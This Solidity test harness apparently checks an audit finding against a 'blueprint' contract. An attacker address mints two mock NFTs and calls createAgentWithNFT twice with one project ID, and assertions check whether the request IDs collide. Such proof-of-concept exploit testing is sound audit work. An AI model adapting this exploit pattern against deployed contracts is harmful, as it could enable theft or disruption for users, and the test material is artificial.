// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        bytes32 pid = keccak256("duplicate-nft-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://example.com/1";
        string memory url2 = "https://example.com/2";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, proposal, address(0), url1, 1);
        bool secondSucceeded;
        bytes32 req2;
        try blueprint.createAgentWithNFT(pid, proposal, address(0), url2, 2) returns (bytes32 r) {
            secondSucceeded = true;
            req2 = r;
        } catch {
            secondSucceeded = false;
        }
        vm.stopPrank();

        // Harmful outcome claimed: both calls succeed and collide on the same request ID.
        // If the precondition is unreachable (second call reverts), this assertion fails,
        // demonstrating the claim is not exploitable.
        assertTrue(secondSucceeded, "second call should succeed for vulnerability");
        assertEq(req1, req2, "requests should collide");
    }
}

